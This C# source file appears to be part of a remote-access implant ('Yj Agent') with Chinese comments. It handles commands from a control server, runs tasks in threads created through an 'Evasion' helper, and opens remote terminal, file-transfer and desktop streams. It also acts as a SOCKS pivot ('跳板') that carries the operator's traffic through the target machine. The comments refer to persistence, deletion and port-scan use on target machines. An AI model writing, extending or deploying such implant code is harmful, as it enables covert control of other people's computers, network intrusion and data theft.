// 自动拆分自 YjAgent.cs（1.0.7）
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public partial class Agent
    {
        void HandleEnv(Dictionary<string, object> env)
        {
            object tObj;
            if (!env.TryGetValue("t", out tObj)) return;
            int t = Convert.ToInt32(tObj);
            object bodyObj;
            env.TryGetValue("b", out bodyObj);
            var body = bodyObj as Dictionary<string, object> ?? new Dictionary<string, object>();

            switch (t)
            {
                case Proto.MSG_TASK:
                    {
                        ResetActivity();
                        object tasksObj;
                        if (!body.TryGetValue("tasks", out tasksObj)) return;
                        var tasks = tasksObj as IList;
                        if (tasks == null) return;
                        foreach (var item in tasks)
                        {
                            var task = item as Dictionary<string, object>;
                            if (task == null) continue;
                            var copy = task;
                            var th = Evasion.Bg(delegate () { ExecTask(copy); }, "yj-tk");
                            th.Start();
                        }
                    }
                    break;
                case Proto.MSG_REGISTER_ACK:
                    {
                        ApplyRegisterAck(body);
                    }
                    break;
                case Proto.MSG_PONG:
                    break;
                case Proto.MSG_STREAM:
                    HandleStream(body);
                    break;
                case Proto.MSG_ERROR:
                    Log("server: " + (body.ContainsKey("msg") ? body["msg"].ToString() : ""));
                    break;
                case Proto.MSG_CONTROL:
                    try
                    {
                        ResetActivity();
                        HandleControl(body);
                    }
                    catch (Exception ex) { Log("control: " + ex.GetType().Name + ": " + ex.Message); }
                    break;
                case Proto.MSG_RELAY:
                    HandleMeshRelay(body);
                    break;
            }
        }

        // ------------------------------------------------------- 流式转发 --
        // 服务端 SOCKS5 监听（127.0.0.1:1080）收到浏览器/curl 的连接后，
        // 把「目标 host:port」用 MSG_STREAM/action=open 发过来，由本机去连。
        // 之后双向数据都走 MSG_STREAM。这就是「跳板」的全部机制。
        void HandleStream(Dictionary<string, object> body)
        {
            string sid = body.ContainsKey("stream") ? Convert.ToString(body["stream"]) : "";
            if (sid == null || sid.Length == 0) return;

            string action = body.ContainsKey("action") ? Convert.ToString(body["action"]) : "";
            if (action == "open")
            {
                string kind = body.ContainsKey("kind") ? Convert.ToString(body["kind"]) : "";
                if (kind == "term")
                {
                    OpenTerm(sid, body);
                    return;
                }
                if (kind == "xfer")
                {
                    OpenXfer(sid, body);
                    return;
                }
                if (kind == "desk")
                {
                    OpenDesk(sid, body);
                    return;
                }
                if (kind != "socks") return;
                string host = body.ContainsKey("host") ? Convert.ToString(body["host"]) : "";
                int port = 0;
                if (body.ContainsKey("port"))
                    try { port = Convert.ToInt32(body["port"]); }
                    catch (Exception) { }
                if (host.Length == 0 || port <= 0) { SendStreamStatus(sid, false); SendStream(sid, null, true); return; }
                // 必须开线程：OpenStream 里要等 connect（最长 15 秒），
                // 在 reader 线程里同步等会把后续所有 data 帧一起卡住。
                string h2 = host;
                int p2 = port;
                var t = Evasion.Bg(delegate () { OpenStream(sid, h2, p2); }, "yj-os");
                t.Start();
                return;
            }

            // F4：term 流优先于 SOCKS slot 分派（两者共享 MSG_STREAM 命名空间）。
            if (HandleTermInput(sid, body)) return;
            if (HandleXferInput(sid, body)) return;
            if (HandleDeskInput(sid, body)) return;

            // data / close：socket 可能还没建好（open 是异步的），
            // 此时把数据先压进 slot 的 early 队列，OpenStream 成功后一次性冲刷。
            // 不做这个缓冲，curl 在 SOCKS 应答后立刻发的 HTTP 请求会全部丢失。
            byte[] data = body.ContainsKey("data") ? body["data"] as byte[] : null;
            bool close = false;
            if (body.ContainsKey("close"))
                try { close = Convert.ToBoolean(body["close"]); } catch (Exception) { }
            StreamSlot slot = GetSlot(sid);
            // 整段在 slot 自己的锁内完成「看有没有 socket + 入队或直发」。
            // 每个 sid 一把锁：用全局锁时持锁做 s.Send 会让一条慢流堵死所有流；
            // 完全不加锁时「查表命中就直接发」会与 OpenStream 的「登记 + 冲刷」
            // 交叉，字节顺序被打乱，curl 的请求头跑到应答之后，目标站点偶发
            // 400。
            lock (slot.Lock)
            {
                if (slot.Sock == null)
                {
                    if (data != null && data.Length > 0)
                    {
                        // early 队列必须有上限。对端在 open 后迟迟建不上连
                        // （或 connect 卡满 15 秒）期间会持续灌数据，
                        // 无上限就是「一条流吃光内存」。
                        if (slot.PendingBytes + data.Length <= PENDING_CAP)
                        {
                            slot.Pending.Add(data);
                            slot.PendingBytes += data.Length;
                        }
                        else
                        {
                            close = true;   // 超限直接放弃这条流
                        }
                    }
                    if (close) slot.CloseAfterFlush = true;
                    return;
                }
                if (data != null && data.Length > 0)
                {
                    try { slot.Sock.Send(data); } catch (Exception) { }
                }
                if (close)
                {
                    try { slot.Sock.Close(); } catch (Exception) { }
                    slot.Sock = null;
                }
            }
            if (close) DropSlot(sid);
        }

        // ------------------------------------------------- 流转发状态 ----
        // 每条 SOCKS 流一个 slot，自带锁。把「socket / early 队列 / 关闭标记」
        // 收在同一个对象里，让「登记 socket 并冲刷 early 数据」成为不可分割的
        // 动作；拆成几个全局字典必然有交叉窗口，双向流上直接表现为字节乱序。
        sealed class StreamSlot
        {
            public readonly object Lock = new object();
            public Socket Sock;
            public readonly List<byte[]> Pending = new List<byte[]>();
            public int PendingBytes;
            public bool CloseAfterFlush;
        }

        const int PENDING_CAP = 1024 * 1024;
        readonly object _slotsLock = new object();
        readonly Dictionary<string, StreamSlot> _slots = new Dictionary<string, StreamSlot>();

        StreamSlot GetSlot(string sid)
        {
            lock (_slotsLock)
            {
                StreamSlot s;
                if (!_slots.TryGetValue(sid, out s))
                {
                    s = new StreamSlot();
                    _slots[sid] = s;
                }
                return s;
            }
        }

        void DropSlot(string sid)
        {
            lock (_slotsLock) { _slots.Remove(sid); }
        }

        /// <summary>把连好的 socket 交给 slot，并在此刻冲刷 early 数据。</summary>
        void AttachSlot(string sid, Socket sock)
        {
            StreamSlot slot = GetSlot(sid);
            bool closeNow = false;
            lock (slot.Lock)
            {
                slot.Sock = sock;
                // 冲刷必须发生在「slot.Sock 赋值之后、锁释放之前」：
                // 这期间 HandleStream 拿不到锁，所以不会有新数据抢跑；
                // 而锁释放后进来的数据看到 slot.Sock 非空，直接 Send，
                // 自然排在已冲刷的字节之后。顺序由锁保证，不靠调用顺序。
                foreach (byte[] b in slot.Pending)
                {
                    try { sock.Send(b); } catch (Exception) { }
                }
                slot.Pending.Clear();
                slot.PendingBytes = 0;
                closeNow = slot.CloseAfterFlush;
            }
            if (closeNow)
            {
                try { sock.Close(); } catch (Exception) { }
                StreamSlot s2 = GetSlot(sid);
                lock (s2.Lock) { if (s2.Sock == sock) s2.Sock = null; }
                DropSlot(sid);
            }
        }

        /// <summary>丢弃一条流的全部状态（建连失败时必须调）。</summary>
        void DropPending(string sid)
        {
            StreamSlot slot;
            lock (_slotsLock)
            {
                if (!_slots.TryGetValue(sid, out slot)) return;
                _slots.Remove(sid);
            }
            lock (slot.Lock)
            {
                slot.Pending.Clear();
                slot.PendingBytes = 0;
            }
        }

        void OpenStream(string sid, string host, int port)
        {
            Socket s = null;
            try
            {
                s = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
                IAsyncResult ar = s.BeginConnect(host, port, null, null);
                if (!ar.AsyncWaitHandle.WaitOne(15000, false))
                {
                    try { s.Close(); } catch (Exception) { }
                    // 建连失败必须把 early 缓冲丢掉。只在冲刷路径里清理的话，
                    // 失败分支根本不走冲刷，每次失败的 SOCKS 连接都会在 _pending
                    // 里留一份数据，portscan / 浏览器连续重试这类场景下内存单调
                    // 增长到 OOM。
                    DropPending(sid);
                    SendStreamStatus(sid, false);
                    SendStream(sid, null, true);
                    return;
                }
                s.EndConnect(ar);
                s.NoDelay = true;
                // 先冲刷 early 数据（AttachSlot 内部完成），再回报状态，
                // 最后才起泵线程，保证「服务端拿到 ok 时，客户端先前
                // 发出的字节已经在路上」。
                AttachSlot(sid, s);
                SendStreamStatus(sid, true);
                var th = Evasion.Bg(delegate () { PumpStream(sid, s); }, "yj-pm");
                th.Start();
            }
            catch (Exception ex)
            {
                Log("openstream " + host + ":" + port + " " + ex.Message);
                try { if (s != null) s.Close(); } catch (Exception) { }
                DropPending(sid);
                SendStreamStatus(sid, false);
                SendStream(sid, null, true);
            }
        }

        /// <summary>回报一条流转发流的建立结果（ok / fail）。</summary>
        void SendStreamStatus(string sid, bool ok)
        {
            var b = new Dictionary<string, object>();
            b["stream"] = sid;
            b["status"] = ok ? "ok" : "fail";
            try
            {
                byte[] env = Proto.Envelope(Proto.MSG_STREAM, b, 0);
                if (Tr is TcpTransport) ((TcpTransport)Tr).SendFrame(env);
                else Tr.Roundtrip(env);
            }
            catch (Exception) { }
        }

        void PumpStream(string sid, Socket s)
        {
            byte[] buf = new byte[16384];
            while (true)
            {
                int n;
                try { n = s.Receive(buf); }
                catch (Exception) { break; }
                if (n <= 0) break;
                byte[] c = new byte[n];
                Buffer.BlockCopy(buf, 0, c, 0, n);
                SendStream(sid, c, false);
            }
            SendStream(sid, null, true);
            try { s.Close(); } catch (Exception) { }
            // 只清理自己这一条 slot，且必须与 slot 里记录的 socket 比对：
            // 同 sid 可能已经被重开（客户端重试），无脑 Remove 会把
            // 新流的状态一起删掉，新流从此收不到数据。
            StreamSlot slot = GetSlot(sid);
            bool mine;
            lock (slot.Lock)
            {
                mine = (slot.Sock == s);
                if (mine) slot.Sock = null;
            }
            if (mine) DropSlot(sid);
        }

        void SendStream(string sid, byte[] data, bool close)
        {
            var b = new Dictionary<string, object>();
            b["stream"] = sid;
            if (data != null && data.Length > 0) b["data"] = data;
            if (close) b["close"] = true;
            try
            {
                byte[] env = Proto.Envelope(Proto.MSG_STREAM, b, 0);
                if (Tr is TcpTransport) ((TcpTransport)Tr).SendFrame(env);
                else Tr.Roundtrip(env);
            }
            catch (Exception) { }
        }

        // 已执行过的 task_id。服务端 requeue_stale 会在重连时把
        // 「发出去了但没等到结果」的任务退回队列重发，目标机其实执行了
        // 只是结果丢了的话，命令会跑第二遍。对 rm / persist 这类命令
        // 跑两遍不是重复而是事故。
        readonly List<long> DoneIds = new List<long>();
        readonly object DoneLock = new object();

        void ExecTask(Dictionary<string, object> task)
        {
            long tid = 0;
            object v;
            if (task.TryGetValue("id", out v) && v != null)
                try { tid = Convert.ToInt64(v); } catch (Exception) { }
            string cmd = task.ContainsKey("cmd") ? task["cmd"].ToString() : "";
            var args = task.ContainsKey("args")
                ? (task["args"] as Dictionary<string, object> ?? new Dictionary<string, object>())
                : new Dictionary<string, object>();

            // 幂等挡板：同一个 id 只执行一次。重复投递时补一条空结果，
            // 让服务端把任务置成完成，别永远停在「已发送」。
            if (tid != 0)
            {
                lock (DoneLock)
                {
                    if (DoneIds.Contains(tid))
                    {
                        var dup = new Dictionary<string, object>();
                        dup["task_id"] = tid;
                        dup["data"] = new byte[0];
                        dup["eof"] = true;
                        dup["status"] = (long)0;
                        try
                        {
                            byte[] de = Proto.Envelope(Proto.MSG_RESULT, dup, tid);
                            if (Tr is TcpTransport) ((TcpTransport)Tr).SendFrame(de);
                        }
                        catch (Exception) { }
                        return;
                    }
                    DoneIds.Add(tid);
                    if (DoneIds.Count > 512) DoneIds.RemoveAt(0);
                }
            }

            Executor.EmitFn emit = delegate (byte[] data, bool eof, int status)
            {
                var b = new Dictionary<string, object>();
                b["task_id"] = tid;
                b["data"] = data ?? new byte[0];
                b["eof"] = eof;
                b["status"] = (long)status;
                try
                {
                    byte[] env = Proto.Envelope(Proto.MSG_RESULT, b, tid);
                    if (Tr is TcpTransport)
                    {
                        ((TcpTransport)Tr).SendFrame(env);
                    }
                    else
                    {
                        // 非 TCP 传输必须消费返回的信封。
                        // beacon 模式下载是每 48KB 一次 POST，服务端会在响应里捎带
                        // 新任务和流控制帧。丢掉 Roundtrip 的返回值，这些全被扔；
                        // 更糟的是任一次 POST 超时只 Log 不中断，后续分片继续读
                        // 完整份文件，服务端拿到的字节流出现空洞。
                        List<Dictionary<string, object>> resp = Tr.Roundtrip(env);
                        if (resp != null && resp.Count > 0)
                            foreach (var e in resp) { try { HandleEnv(e); } catch (Exception) { } }
                    }
                }
                catch (Exception ex)
                {
                    // 传输层失败必须让上层知道：置位中止标志，CmdDownload
                    // 的读循环据此 break，再补一帧 status=3 的失败结果，
                    // 而不是继续把剩余分片往一个已经断掉的通道里灌。
                    Ex.emitFailed = true;
                    Log("emit: " + ex.Message);
                }
            };

            // 兜底：任何一条命令内部抛出未捕获异常，都不能让任务线程
            // 带着异常退出（线程一死，连接还在、心跳还在，但再也不执行任务，
            // 表现为「假活」）。这里必须把结果报回服务端，而不是静默消失。
            Ex.emitFailed = false;   // 每条任务独立的发送状态
            try
            {
                Ex.Run(cmd, args, emit);
            }
            catch (Exception ex)
            {
                try
                {
                    emit(Encoding.UTF8.GetBytes("执行异常: " + ex.GetType().Name + ": " + ex.Message), true, 1);
                }
                catch (Exception) { }
                Log("task " + tid + " (" + cmd + ") threw: " + ex);
            }
        }
    }
}
